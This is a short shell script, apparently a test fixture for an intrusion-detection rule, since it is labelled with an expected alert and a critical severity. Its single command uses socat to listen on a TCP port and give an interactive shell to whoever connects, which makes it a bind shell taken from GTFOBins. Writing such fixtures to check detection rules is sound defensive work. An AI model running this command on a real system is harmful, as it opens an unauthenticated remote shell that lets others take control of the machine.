#!/bin/sh
# @file socat-listen-nofork.sh
# @brief Socat listens, accepts one connection and becomes sh on it.
# @author Santiago Caicedo
#
# source: GTFOBins, socat, bind shell, with nofork
# mode: bind-tcp
# needs: socat
# expect: alert
# rule: R1
# severity: critical

exec socat "TCP-LISTEN:$2,bind=$1,reuseaddr" EXEC:'sh -i',nofork
